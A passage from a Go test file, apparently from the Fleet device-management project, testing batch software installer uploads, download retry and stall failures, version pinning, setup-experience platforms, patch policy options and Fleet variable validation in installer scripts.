			svc.keyValueStore = kvs
			store := &mocksoftware.SoftwareInstallerStore{
				ExistsFunc: func(ctx context.Context, id string) (bool, error) {
					return id == c.cachedHash && c.bytesInStore, nil
				},
				PutFunc: func(context.Context, string, io.ReadSeeker) error { return nil },
			}

			svc.softwareInstallStore = store

			payload := &fleet.SoftwareInstallerPayload{
				Slug: new("zoom/darwin"),
				MaintainedApp: &fleet.MaintainedApp{
					ID:               7,
					Name:             "Zoom",
					Slug:             "zoom/darwin",
					Platform:         "darwin",
					UniqueIdentifier: "us.zoom.xos",
				},
			}

			svc.softwareBatchUpload("req-uuid", new(teamID), 1, []*fleet.SoftwareInstallerPayload{payload}, false)

			require.Equal(t, c.wantDownload, downloads.Load() > 0, "installer download")
			require.Len(t, applied, 1)
			require.Equal(t, c.wantStorageID, applied[0].StorageID)
			require.Equal(t, !c.wantDownload, applied[0].FMAVersionCached)
			require.Equal(t, c.wantDownload, store.PutFuncInvoked)
		})
	}
}

func TestBatchSetSoftwareInstallersStopsAfterFirstFailure(t *testing.T) {
	dev_mode.SetOverride("FLEET_DEV_BATCH_RETRY_INTERVAL", "1ms", t)

	kvs, getKey := inMemoryKeyValueStore()

	var downloads [3]atomic.Int32
	installerSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/a.pkg":
			downloads[0].Add(1)
		case "/b.pkg":
			downloads[1].Add(1)
		case "/c.pkg":
			downloads[2].Add(1)
		}
		http.Error(w, "download failed", http.StatusInternalServerError)
	}))
	t.Cleanup(installerSrv.Close)

	ds := new(mock.Store)
	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
		return &fleet.AppConfig{}, nil
	}
	ds.GetTeamsWithInstallerByHashFunc = func(ctx context.Context, sha256, url string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
		return nil, nil
	}

	svc := newTestService(t, ds)
	svc.keyValueStore = kvs
	svc.logger = slog.New(slog.NewTextHandler(io.Discard, nil))

	ctx := viewer.NewContext(t.Context(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	payloads := []*fleet.SoftwareInstallerPayload{
		{URL: installerSrv.URL + "/a.pkg", AlwaysDownload: true},
		{URL: installerSrv.URL + "/b.pkg", AlwaysDownload: true},
		{URL: installerSrv.URL + "/c.pkg", AlwaysDownload: true},
	}
	requestUUID, err := svc.BatchSetSoftwareInstallers(ctx, "", payloads, true)
	require.NoError(t, err)

	require.Eventually(t, func() bool {
		status := getKey(batchSoftwarePrefix + requestUUID)
		return status != nil && strings.HasPrefix(*status, batchSetFailedPrefix)
	}, 10*time.Second, 50*time.Millisecond, "batch never failed")
	require.Positive(t, downloads[0].Load())
	require.Zero(t, downloads[1].Load())
	require.Zero(t, downloads[2].Load())
}

// Not parallel: it shortens the package-level stall timeout.
func TestBatchSetSoftwareInstallersFailsOnStalledDownload(t *testing.T) {
	dev_mode.SetOverride("FLEET_DEV_BATCH_RETRY_INTERVAL", "1ms", t)
	orig := installerDownloadStallTimeout
	installerDownloadStallTimeout = 300 * time.Millisecond
	t.Cleanup(func() { installerDownloadStallTimeout = orig })

	kvs, getKey := inMemoryKeyValueStore()

	var downloads [3]atomic.Int32
	installerSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/a.pkg":
			// Headers and a few bytes, then nothing until the client gives up and closes the connection.
			downloads[0].Add(1)
			w.Header().Set("Content-Length", "1024")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("partial"))
			w.(http.Flusher).Flush()
			<-r.Context().Done()
		case "/b.pkg":
			downloads[1].Add(1)
		case "/c.pkg":
			downloads[2].Add(1)
		}
	}))
	t.Cleanup(installerSrv.Close)

	ds := new(mock.Store)
	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
		return &fleet.AppConfig{}, nil
	}
	ds.GetTeamsWithInstallerByHashFunc = func(ctx context.Context, sha256, url string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
		return nil, nil
	}

	svc := newTestService(t, ds)
	svc.keyValueStore = kvs
	svc.logger = slog.New(slog.NewTextHandler(io.Discard, nil))

	ctx := viewer.NewContext(t.Context(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	payloads := []*fleet.SoftwareInstallerPayload{
		{URL: installerSrv.URL + "/a.pkg", AlwaysDownload: true},
		{URL: installerSrv.URL + "/b.pkg", AlwaysDownload: true},
		{URL: installerSrv.URL + "/c.pkg", AlwaysDownload: true},
	}
	requestUUID, err := svc.BatchSetSoftwareInstallers(ctx, "", payloads, true)
	require.NoError(t, err)

	var status string
	require.Eventually(t, func() bool {
		s := getKey(batchSoftwarePrefix + requestUUID)
		if s == nil || !strings.HasPrefix(*s, batchSetFailedPrefix) {
			return false
		}
		status = *s
		return true
	}, 10*time.Second, 50*time.Millisecond, "batch never failed")
	require.Contains(t, status, "no data received")
	require.EqualValues(t, fleet.BatchDownloadMaxRetries, downloads[0].Load())
	require.Zero(t, downloads[1].Load())
	require.Zero(t, downloads[2].Load())
}

func TestGetBatchSetSoftwareInstallersResultMissingDeletedKey(t *testing.T) {
	t.Parallel()

	// Status key exists (completed) but the deleted-packages key is missing or
	// expired: must degrade to an empty list, not an error.
	completed := batchSetCompleted
	kvs := &redismock.KeyValueStore{
		GetFunc: func(ctx context.Context, key string) (*string, error) {
			if key == batchSoftwarePrefix+"test-uuid" {
				return &completed, nil
			}
			return nil, nil
		},
	}

	ds := new(mock.Store)
	svc := newTestService(t, ds)
	svc.keyValueStore = kvs
	svc.logger = slog.New(slog.NewTextHandler(io.Discard, nil))

	ctx := viewer.NewContext(t.Context(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	result, err := svc.GetBatchSetSoftwareInstallersResult(ctx, "", "test-uuid", true)
	require.NoError(t, err)
	require.Equal(t, fleet.BatchSetSoftwareInstallersStatusCompleted, result.Status)
	require.Empty(t, result.Message)
	require.Empty(t, result.Packages)
	require.Empty(t, result.DeletedPackages)
	require.Empty(t, result.DownloadProgress)
}

func TestVersionMatchesMajor(t *testing.T) {
	// Versions taken from ee/maintained-apps/outputs; most are not valid semver. The leading dot-segment is
	// compared as a string, so a leading-zero or bare major stays distinct from "2"/"10"/"12".
	cases := []struct {
		version      string
		majorVersion string
		want         bool
	}{
		{"149.1.91.172", "149", true},
		{"149.1.91.172", "150", false},
		{"149.1.91.172", "14", false},
		{"6.0.4.11438", "6", true},
		{"25.0.208.0", "25", true},
		{"221.0.0.0.0", "221", true},
		{"0.2026.06.10.09.27.01", "0", true},
		{"8.0.47.CE", "8", true},
		{"2.2.18d", "2", true},
		{"1.2.92.148.g882cc571", "1", true},
		{"114.0.4-release.20250509.32955", "114", true},
		{"2026.05.0+218", "2026", true},
		{"02.07.01.62", "02", true},
		{"02.07.01.62", "2", false},
		{"20250302", "20250302", true},
		{"183", "183", true},
		{"149", "149", true},
		{"1.21b", "1", true},
		{"10.0.1", "1", false},
		{"12.0", "1", false},
	}
	for _, c := range cases {
		assert.Equalf(t, c.want, versionMatchesMajor(c.version, c.majorVersion), "version %q caret ^%s", c.version, c.majorVersion)
	}
}

func TestParsePinnedVersion(t *testing.T) {
	cases := []struct {
		name      string
		version   string
		wantMajor string
		wantCaret bool
		wantErr   string
	}{
		{name: "latest is empty", version: "", wantMajor: "", wantCaret: false},
		{name: "literal 4-component is not a caret", version: "149.0.7827.115", wantMajor: "149.0.7827.115", wantCaret: false},
		{name: "caret major", version: "^149", wantMajor: "149", wantCaret: true},
		{name: "caret leading-zero major", version: "^02", wantMajor: "02", wantCaret: true},
		{name: "empty caret", version: "^", wantErr: errEmptyCaretVersion.Error()},
		{name: "caret with minor", version: "^149.0", wantErr: errNonMajorVersion.Error()},
		{name: "caret 4-component", version: "^149.1.91.172", wantErr: errNonMajorVersion.Error()},
		{name: "caret non-numeric", version: "^abc", wantErr: errNonMajorVersion.Error()},
	}
	for _, c := range cases {
		major, caret, err := parsePinnedVersion(t.Context(), c.version)
		if c.wantErr != "" {
			require.ErrorContainsf(t, err, c.wantErr, "case %s", c.name)
			continue
		}
		require.NoErrorf(t, err, "case %s", c.name)
		assert.Equalf(t, c.wantMajor, major, "case %s", c.name)
		assert.Equalf(t, c.wantCaret, caret, "case %s", c.name)
	}
}

func TestNormalizeSetupExperiencePlatforms(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name      string
		input     []string
		extension string
		platform  string
		want      []string
		wantErr   string
	}{
		{name: "empty input", input: nil, extension: "sh", want: []string{}},
		{name: "sh darwin", input: []string{"darwin"}, extension: "sh", want: []string{"darwin"}},
		{name: "sh linux", input: []string{"linux"}, extension: "sh", want: []string{"linux"}},
		{name: "sh both platforms", input: []string{"darwin", "linux"}, extension: "sh", want: []string{"darwin", "linux"}},
		{name: "sh dedupe", input: []string{"darwin", "DARWIN", "darwin"}, extension: "sh", want: []string{"darwin"}},
		{name: "sh case + whitespace", input: []string{" Darwin ", "LINUX"}, extension: "sh", want: []string{"darwin", "linux"}},
		{name: "sh macos rejected", input: []string{"macos"}, extension: "sh", wantErr: `platform "macos" is not a valid "setup_experience_platform" value for a .sh package`},
		{name: "pkg any rejected", input: []string{"darwin"}, extension: "pkg", wantErr: `setup_experience_platform is not supported for a .pkg package`},
		{name: "msi any rejected", input: []string{"darwin"}, extension: "msi", wantErr: `setup_experience_platform is not supported for a .msi package`},
		{name: "sh unsupported windows", input: []string{"windows"}, extension: "sh", wantErr: `platform "windows" is not a valid "setup_experience_platform" value for a .sh package`},
		{name: "py darwin", input: []string{"darwin"}, extension: "py", want: []string{"darwin"}},
		{name: "py linux", input: []string{"linux"}, extension: "py", want: []string{"linux"}},
		{name: "py both platforms", input: []string{"darwin", "linux"}, extension: "py", want: []string{"darwin", "linux"}},
		{name: "py unsupported windows", input: []string{"windows"}, extension: "py", wantErr: `platform "windows" is not a valid "setup_experience_platform" value for a .py package`},
		{name: "empty string skipped", input: []string{""}, extension: "sh", want: []string{}},
		{name: "ipa ios", input: []string{"ios"}, extension: "ipa", want: []string{"ios"}},
		{name: "ipa ipados", input: []string{"ipados"}, extension: "ipa", want: []string{"ipados"}},
		{name: "ipa both platforms", input: []string{"ios", "ipados"}, extension: "ipa", want: []string{"ios", "ipados"}},
		{name: "ipa darwin rejected", input: []string{"darwin"}, extension: "ipa", wantErr: `platform "darwin" is not a valid "setup_experience_platform" value for a .ipa package`},
		{name: "ios ipa tvos rejected", input: []string{"tvos"}, extension: "ipa", platform: "ios", wantErr: `platform "tvos" is not a valid "setup_experience_platform" value for a .ipa package (allowed: ios, ipados)`},
		{name: "tvos ipa tvos", input: []string{"tvos"}, extension: "ipa", platform: "tvos", want: []string{"tvos"}},
		{name: "tvos ipa ios rejected", input: []string{"ios"}, extension: "ipa", platform: "tvos", wantErr: `platform "ios" is not a valid "setup_experience_platform" value for a .ipa package (allowed: tvos)`},
		{name: "tvos ipa ipados rejected", input: []string{"tvos", "ipados"}, extension: "ipa", platform: "tvos", wantErr: `platform "ipados" is not a valid "setup_experience_platform" value for a .ipa package (allowed: tvos)`},
		{name: "ps1 unsupported entirely", input: []string{"darwin"}, extension: "ps1", wantErr: `setup_experience_platform is not supported for a .ps1 package`},
		{name: "exe unsupported entirely", input: []string{"windows"}, extension: "exe", wantErr: `setup_experience_platform is not supported for a .exe package`},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := normalizeSetupExperiencePlatforms(c.input, c.extension, c.platform)
			if c.wantErr != "" {
				require.Error(t, err)
				require.Contains(t, err.Error(), c.wantErr)
				return
			}
			require.NoError(t, err)
			// nil vs empty-slice noise: compare both as normalized empty.
			if len(c.want) == 0 {
				assert.Empty(t, got)
				return
			}
			assert.Equal(t, c.want, got)
		})
	}
}

// TestSetupExperiencePlatformsForBareIPABoolean is the regression test for the
// bare setup_experience boolean landing on an arbitrary platform row: on a
// hash-matched re-apply the base payload can be the iPadOS row, so the boolean
// must be pinned to an explicit iOS platform list before any per-platform
// derivation happens.
func TestSetupExperiencePlatformsForBareIPABoolean(t *testing.T) {
	t.Parallel()

	explicit := &[]string{"ipados"}

	cases := []struct {
		name           string
		extension      string
		platform       string
		setupPlatforms *[]string
		installFlag    *bool
		want           *[]string
	}{
		{name: "bare true on ipa pins to ios", extension: "ipa", platform: "ios", installFlag: new(true), want: &[]string{"ios"}},
		{name: "bare true on the ipados row pins to ios", extension: "ipa", platform: "ipados", installFlag: new(true), want: &[]string{"ios"}},
		{name: "bare true on a tvos ipa pins to tvos", extension: "ipa", platform: "tvos", installFlag: new(true), want: &[]string{"tvos"}},
		{name: "bare false on a tvos ipa passes through", extension: "ipa", platform: "tvos", installFlag: new(false), want: nil},
		{name: "explicit list wins over boolean", extension: "ipa", setupPlatforms: explicit, installFlag: new(true), want: explicit},
		{name: "bare false passes through", extension: "ipa", installFlag: new(false), want: nil},
		{name: "nothing set passes through", extension: "ipa", want: nil},
		{name: "non-ipa passes through", extension: "pkg", installFlag: new(true), want: nil},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := setupExperiencePlatformsForBareIPABoolean(c.extension, c.platform, c.setupPlatforms, c.installFlag)
			if c.want == nil {
				require.Nil(t, got)
				return
			}
			require.NotNil(t, got)
			assert.Equal(t, *c.want, *got)
		})
	}
}

// TestInstallDuringSetupForFannedOutPlatform is the regression test for the
// .ipa batch fan-out sharing the base payload's InstallDuringSetup pointer:
// the fanned-out platform must get its own value derived from
// setup_experience_platform, never the base platform's answer.
func TestInstallDuringSetupForFannedOutPlatform(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name           string
		setupPlatforms *[]string
		baseFlag       *bool
		platform       string
		want           *bool
	}{
		{name: "platform list selects the fanned platform", setupPlatforms: &[]string{"ipados"}, baseFlag: new(false), platform: "ipados", want: new(true)},
		{name: "platform list excludes the fanned platform", setupPlatforms: &[]string{"ios"}, baseFlag: new(true), platform: "ipados", want: new(false)},
		{name: "platform list selects both", setupPlatforms: &[]string{"ios", "ipados"}, baseFlag: new(true), platform: "ipados", want: new(true)},
		{name: "bare boolean only targets the base platform", setupPlatforms: nil, baseFlag: new(true), platform: "ipados", want: new(false)},
		{name: "explicit false stays false on both", setupPlatforms: nil, baseFlag: new(false), platform: "ipados", want: new(false)},
		{name: "nothing set preserves stored value", setupPlatforms: nil, baseFlag: nil, platform: "ipados", want: nil},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := installDuringSetupForFannedOutPlatform(c.setupPlatforms, c.baseFlag, c.platform)
			if c.want == nil {
				require.Nil(t, got)
				return
			}
			require.NotNil(t, got)
			assert.Equal(t, *c.want, *got)
			require.NotSame(t, c.baseFlag, got, "fanned-out payload must not share the base payload's pointer")
		})
	}
}

func TestPlanPatchPolicy(t *testing.T) {
	titleID := uint(42)
	teamID := uint(0)
	fmaInstaller := &fleet.SoftwareInstaller{TitleID: &titleID, FleetMaintainedAppID: new(uint(7)), PreInstallQuery: "SELECT old;"}
	nonFMAInstaller := &fleet.SoftwareInstaller{TitleID: &titleID}
	macFMAInstaller := &fleet.SoftwareInstaller{TitleID: &titleID, FleetMaintainedAppID: new(uint(7)), Platform: "darwin"}
	windowsFMAInstaller := &fleet.SoftwareInstaller{TitleID: &titleID, FleetMaintainedAppID: new(uint(7)), Platform: "windows"}

	payload := func(patch *bool, patchWhenClosed *bool) *fleet.UpdateSoftwareInstallerPayload {
		return &fleet.UpdateSoftwareInstallerPayload{TitleID: titleID, TeamID: &teamID, Patch: patch, PatchWhenClosed: patchWhenClosed}
	}

	// patch_when_closed set without patch enabled is rejected, whether patch is omitted with no
	// existing policy or explicitly disabled.
	t.Run("rejects patch_when_closed without patch", func(t *testing.T) {
		_, _, _, _, err := planPatchPolicy(payload(nil, new(true)), fmaInstaller, nil)
		require.ErrorContains(t, err, `"patch" must be true`)
		_, _, _, _, err = planPatchPolicy(payload(new(false), new(true)), fmaInstaller, nil)
		require.ErrorContains(t, err, `"patch" must be true`)
	})

	// While patch_when_closed is on, the user pre-install query is managed and can't be edited.
	t.Run("rejects pre-install edit while managed", func(t *testing.T) {
		p := payload(nil, nil)
		p.PreInstallQuery = new("SELECT changed;")
		_, _, _, _, err := planPatchPolicy(p, fmaInstaller, &fleet.PatchPolicyData{ID: 9, PatchWhenClosed: true})
		require.ErrorContains(t, err, "managed by Fleet")
	})

	// A pre-install edit on a non-FMA package is never managed; nothing to plan.
	t.Run("allows pre-install edit on non-FMA package", func(t *testing.T) {
		p := payload(nil, nil)
		p.PreInstallQuery = new("SELECT changed;")
		patchFlag, _, _, _, err := planPatchPolicy(p, nonFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchWhenClosed: true})
		require.NoError(t, err)
		assert.False(t, patchFlag)
	})

	// patch:true with no existing policy plans a create with patch_when_closed on.
	t.Run("creates when no policy exists", func(t *testing.T) {
		patchFlag, patchWhenClosedFlag, _, _, err := planPatchPolicy(payload(new(true), new(true)), fmaInstaller, nil)
		require.NoError(t, err)
		assert.True(t, patchFlag)
		assert.True(t, patchWhenClosedFlag)
	})

	// patch:true with patch_when_closed omitted defaults a new policy to "only when closed".
	t.Run("new policy defaults to patch_when_closed", func(t *testing.T) {
		_, patchWhenClosedFlag, _, _, err := planPatchPolicy(payload(new(true), nil), fmaInstaller, nil)
		require.NoError(t, err)
		assert.True(t, patchWhenClosedFlag)
	})

	// patch:false disables the existing patch policy.
	t.Run("disables when patch off", func(t *testing.T) {
		patchFlag, _, _, _, err := planPatchPolicy(payload(new(false), nil), fmaInstaller, &fleet.PatchPolicyData{ID: 9})
		require.NoError(t, err)
		assert.False(t, patchFlag)
	})

	// Toggling patch_when_closed on an existing policy keeps patch on and flips the value.
	t.Run("updates patch_when_closed on existing policy", func(t *testing.T) {
		patchFlag, patchWhenClosedFlag, _, _, err := planPatchPolicy(payload(nil, new(true)), fmaInstaller, &fleet.PatchPolicyData{ID: 9, PatchWhenClosed: false})
		require.NoError(t, err)
		assert.True(t, patchFlag)
		assert.True(t, patchWhenClosedFlag)
	})

	// A pre-install edit is allowed when the title's patch policy has patch_when_closed off.
	t.Run("pre-install edit allowed when patch_when_closed is off", func(t *testing.T) {
		p := payload(nil, nil)
		p.PreInstallQuery = new("SELECT changed;")
		_, patchWhenClosedFlag, _, _, err := planPatchPolicy(p, fmaInstaller, &fleet.PatchPolicyData{ID: 9, PatchWhenClosed: false})
		require.NoError(t, err)
		assert.False(t, patchWhenClosedFlag)
	})

	// An explicit notify_before_patching turns off the new-policy patch_when_closed default, so a
	// caller that only asks for notify doesn't trip the mutual-exclusion rule.
	t.Run("notify_before_patching displaces the patch_when_closed default", func(t *testing.T) {
		p := payload(new(true), nil)
		p.NotifyBeforePatching = new(true)
		_, patchWhenClosedFlag, notifyFlag, _, err := planPatchPolicy(p, macFMAInstaller, nil)
		require.NoError(t, err)
		assert.False(t, patchWhenClosedFlag)
		assert.True(t, notifyFlag)
	})

	// Switching a title that already patches when closed over to notify clears the old option
	// rather than rejecting a request that never asked for both.
	t.Run("notify_before_patching displaces patch_when_closed on an existing policy", func(t *testing.T) {
		p := payload(nil, nil)
		p.NotifyBeforePatching = new(true)
		patchFlag, patchWhenClosedFlag, notifyFlag, _, err := planPatchPolicy(p, macFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchWhenClosed: true})
		require.NoError(t, err)
		assert.True(t, patchFlag)
		assert.False(t, patchWhenClosedFlag)
		assert.True(t, notifyFlag)
	})

	// Either patch option needs patch enabled, even when clearing it.
	t.Run("rejects notify_before_patching without patch", func(t *testing.T) {
		p := payload(nil, nil)
		p.NotifyBeforePatching = new(true)
		_, _, _, _, err := planPatchPolicy(p, macFMAInstaller, nil)
		require.ErrorContains(t, err, `"patch" must be true`)
		p.NotifyBeforePatching = new(false)
		_, _, _, _, err = planPatchPolicy(p, macFMAInstaller, nil)
		require.ErrorContains(t, err, `"patch" must be true`)
	})

	// Asking for both at once is rejected.
	t.Run("rejects both patch options", func(t *testing.T) {
		p := payload(new(true), new(true))
		p.NotifyBeforePatching = new(true)
		_, _, _, _, err := planPatchPolicy(p, macFMAInstaller, nil)
		require.ErrorContains(t, err, fleet.ErrPolicyPatchOptionsMutuallyExclusive.Error())
	})

	// Fleet Desktop has no notify command on Windows yet.
	t.Run("rejects notify_before_patching on a windows app", func(t *testing.T) {
		p := payload(new(true), nil)
		p.NotifyBeforePatching = new(true)
		_, _, _, _, err := planPatchPolicy(p, windowsFMAInstaller, nil)
		require.ErrorContains(t, err, "only available for macOS Fleet-maintained apps")
	})

	// The pre-install query is managed while notify_before_patching is in effect, same as
	// patch_when_closed.
	t.Run("rejects pre-install edit while notify_before_patching is on", func(t *testing.T) {
		p := payload(nil, nil)
		p.PreInstallQuery = new("SELECT changed;")
		_, _, _, _, err := planPatchPolicy(p, macFMAInstaller, &fleet.PatchPolicyData{ID: 9, NotifyBeforePatching: true})
		require.ErrorContains(t, err, "managed by Fleet")
	})

	t.Run("patch_deadline alone displaces the patch_when_closed default", func(t *testing.T) {
		p := payload(new(true), nil)
		p.PatchDeadline = new(true)
		patchFlag, patchWhenClosedFlag, notifyFlag, deadlineFlag, err := planPatchPolicy(p, macFMAInstaller, nil)
		require.NoError(t, err)
		assert.True(t, patchFlag)
		assert.False(t, patchWhenClosedFlag)
		assert.False(t, notifyFlag)
		assert.True(t, deadlineFlag)
	})

	t.Run("patch_deadline displaces patch_when_closed on an existing policy", func(t *testing.T) {
		p := payload(nil, nil)
		p.PatchDeadline = new(true)
		_, patchWhenClosedFlag, _, deadlineFlag, err := planPatchPolicy(p, macFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchWhenClosed: true})
		require.NoError(t, err)
		assert.False(t, patchWhenClosedFlag)
		assert.True(t, deadlineFlag)
	})

	t.Run("patch_deadline displaces notify_before_patching on an existing policy", func(t *testing.T) {
		p := payload(nil, nil)
		p.PatchDeadline = new(true)
		_, patchWhenClosedFlag, notifyFlag, deadlineFlag, err := planPatchPolicy(p, macFMAInstaller, &fleet.PatchPolicyData{ID: 9, NotifyBeforePatching: true})
		require.NoError(t, err)
		assert.False(t, patchWhenClosedFlag)
		assert.False(t, notifyFlag)
		assert.True(t, deadlineFlag)
	})

	t.Run("notify_before_patching displaces patch_deadline on an existing policy", func(t *testing.T) {
		p := payload(nil, nil)
		p.NotifyBeforePatching = new(true)
		_, patchWhenClosedFlag, notifyFlag, deadlineFlag, err := planPatchPolicy(p, macFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchDeadline: true})
		require.NoError(t, err)
		assert.False(t, patchWhenClosedFlag)
		assert.True(t, notifyFlag)
		assert.False(t, deadlineFlag)
	})

	t.Run("patch_when_closed displaces patch_deadline on an existing policy", func(t *testing.T) {
		_, patchWhenClosedFlag, notifyFlag, deadlineFlag, err := planPatchPolicy(payload(nil, new(true)), macFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchDeadline: true})
		require.NoError(t, err)
		assert.True(t, patchWhenClosedFlag)
		assert.False(t, notifyFlag)
		assert.False(t, deadlineFlag)
	})

	t.Run("omitted patch_deadline keeps the existing value", func(t *testing.T) {
		_, patchWhenClosedFlag, notifyFlag, deadlineFlag, err := planPatchPolicy(payload(nil, nil), macFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchDeadline: true})
		require.NoError(t, err)
		assert.False(t, patchWhenClosedFlag)
		assert.False(t, notifyFlag)
		assert.True(t, deadlineFlag)
	})

	t.Run("explicit patch_deadline false clears it", func(t *testing.T) {
		p := payload(nil, new(true))
		p.PatchDeadline = new(false)
		_, patchWhenClosedFlag, _, deadlineFlag, err := planPatchPolicy(p, macFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchDeadline: true})
		require.NoError(t, err)
		assert.True(t, patchWhenClosedFlag)
		assert.False(t, deadlineFlag)
	})

	t.Run("rejects patch_deadline with another option", func(t *testing.T) {
		p := payload(new(true), new(true))
		p.PatchDeadline = new(true)
		_, _, _, _, err := planPatchPolicy(p, macFMAInstaller, nil)
		require.ErrorContains(t, err, fleet.ErrPolicyPatchOptionsMutuallyExclusive.Error())

		p = payload(new(true), nil)
		p.NotifyBeforePatching = new(true)
		p.PatchDeadline = new(true)
		_, _, _, _, err = planPatchPolicy(p, macFMAInstaller, nil)
		require.ErrorContains(t, err, fleet.ErrPolicyPatchOptionsMutuallyExclusive.Error())
	})

	t.Run("rejects patch_deadline without patch", func(t *testing.T) {
		p := payload(nil, nil)
		p.PatchDeadline = new(true)
		_, _, _, _, err := planPatchPolicy(p, macFMAInstaller, nil)
		require.ErrorContains(t, err, `If "patch_deadline" is set, "patch" must be true.`)
		p.PatchDeadline = new(false)
		_, _, _, _, err = planPatchPolicy(p, macFMAInstaller, nil)
		require.ErrorContains(t, err, `If "patch_deadline" is set, "patch" must be true.`)
	})

	t.Run("rejects patch_deadline on a windows app", func(t *testing.T) {
		p := payload(new(true), nil)
		p.PatchDeadline = new(true)
		_, _, _, _, err := planPatchPolicy(p, windowsFMAInstaller, nil)
		require.ErrorContains(t, err, fleet.ErrPolicyPatchDeadlineRequiresMacOS.Error())
	})

	t.Run("rejects pre-install edit while patch_deadline is on", func(t *testing.T) {
		p := payload(nil, nil)
		p.PreInstallQuery = new("SELECT changed;")
		_, _, _, _, err := planPatchPolicy(p, macFMAInstaller, &fleet.PatchPolicyData{ID: 9, PatchDeadline: true})
		require.ErrorContains(t, err, `"pre_install_query" is managed by Fleet and can't be set directly while "patch_deadline" is enabled.`)
	})

	t.Run("patch_deadline on a non-FMA installer plans nothing", func(t *testing.T) {
		p := payload(new(true), nil)
		p.PatchDeadline = new(true)
		patchFlag, _, _, deadlineFlag, err := planPatchPolicy(p, nonFMAInstaller, nil)
		require.NoError(t, err)
		assert.False(t, patchFlag)
		assert.False(t, deadlineFlag)
	})
}

func TestValidateFleetVariablesOnInstallerScripts(t *testing.T) {
	premiumCtx := license.NewContext(context.Background(), &fleet.LicenseInfo{Tier: fleet.TierPremium})
	freeCtx := license.NewContext(context.Background(), &fleet.LicenseInfo{Tier: fleet.TierFree})

	good := "echo $FLEET_VAR_HOST_UUID and ${FLEET_VAR_HOST_END_USER_IDP_USERNAME}"
	bad := "echo $FLEET_VAR_NONEXISTENT"
	plain := "echo hello"

	t.Run("no variables passes on both tiers", func(t *testing.T) {
		for _, ctx := range []context.Context{premiumCtx, freeCtx} {
			require.NoError(t, validateFleetVariablesOnInstallerScripts(ctx, &plain, nil, &plain))
		}
	})

	t.Run("supported variables pass on premium", func(t *testing.T) {
		require.NoError(t, validateFleetVariablesOnInstallerScripts(premiumCtx, &good, &good, &good))
	})

	t.Run("unsupported variable names the script", func(t *testing.T) {
		err := validateFleetVariablesOnInstallerScripts(premiumCtx, &plain, &bad, nil)
		require.ErrorContains(t, err, "post-install script")
		require.ErrorContains(t, err, "Fleet variable $FLEET_VAR_NONEXISTENT is not supported in scripts.")

		err = validateFleetVariablesOnInstallerScripts(premiumCtx, &bad, nil, &bad)
		var iae *fleet.InvalidArgumentError
		require.ErrorAs(t, err, &iae)
		invalid := iae.Invalid()
		require.Len(t, invalid, 2)
		require.Equal(t, "install script", invalid[0]["name"])
		require.Equal(t, "uninstall script", invalid[1]["name"])
	})

	t.Run("any variable on free returns license error", func(t *testing.T) {
		err := validateFleetVariablesOnInstallerScripts(freeCtx, &plain, nil, &good)
		require.ErrorIs(t, err, fleet.ErrMissingLicense)
	})
}

func TestUpdateSoftwareInstallerScriptEditedFlags(t *testing.T) {
	const (
		titleID           = uint(42)
		installerID       = uint(7)
		storedInstall     = "#!/bin/sh\ninstall\n"
		storedUninstall   = "#!/bin/sh\nuninstall\n"
		manifestInstall   = "#!/bin/sh\nmanifest install\n"
		manifestUninstall = "#!/bin/sh\nmanifest uninstall\n"
	)

	// setup returns the service plus a reader for whatever payload reached the
	// datastore, which is where the computed flags land.
	setup := func(t *testing.T, installEdited bool, uninstallEdited bool, manifestVersion string, pinnedVersion string, extensions ...string) (*Service, context.Context, func() *fleet.UpdateSoftwareInstallerPayload) {
		t.Helper()
		ds := new(mock.Store)
		svc, baseSvc := newTestServiceWithMock(t, ds)
		svc.logger = slog.New(slog.DiscardHandler)
		teamID := uint(0)
		fmaID := uint(3)
		extension := "pkg"
		if len(extensions) > 0 {
			extension = extensions[0]
		}
		installer := &fleet.SoftwareInstaller{
			TeamID:                &teamID,
			TitleID:               new(titleID),
			InstallerID:           installerID,
			Name:                  "app." + extension,
			Extension:             extension,
			Version:               "1.0",
			Platform:              "darwin",
			PackageIDList:         "com.example.app",
			FleetMaintainedAppID:  &fmaID,
			InstallScript:         storedInstall,
			UninstallScript:       storedUninstall,
			InstallScriptEdited:   installEdited,
			UninstallScriptEdited: uninstallEdited,
		}

		manifestServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			assert.NoError(t, json.NewEncoder(w).Encode(ma.FMAManifestFile{
				Versions: []*ma.FMAManifestApp{{
					Version:            manifestVersion,
					InstallerURL:       "https://example.com/app." + extension,
					InstallScriptRef:   "installscript",
					UninstallScriptRef: "uninstallscript",
				}},
				Refs: map[string]string{
					"installscript":   manifestInstall,
					"uninstallscript": manifestUninstall,
				},
			}))
		}))
		t.Cleanup(manifestServer.Close)
		dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_BASE_URL", manifestServer.URL, t)
		dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_FALLBACK_BASE_URL", manifestServer.URL, t)

		ds.ValidateEmbeddedSecretsFunc = func(context.Context, []string) error { return nil }
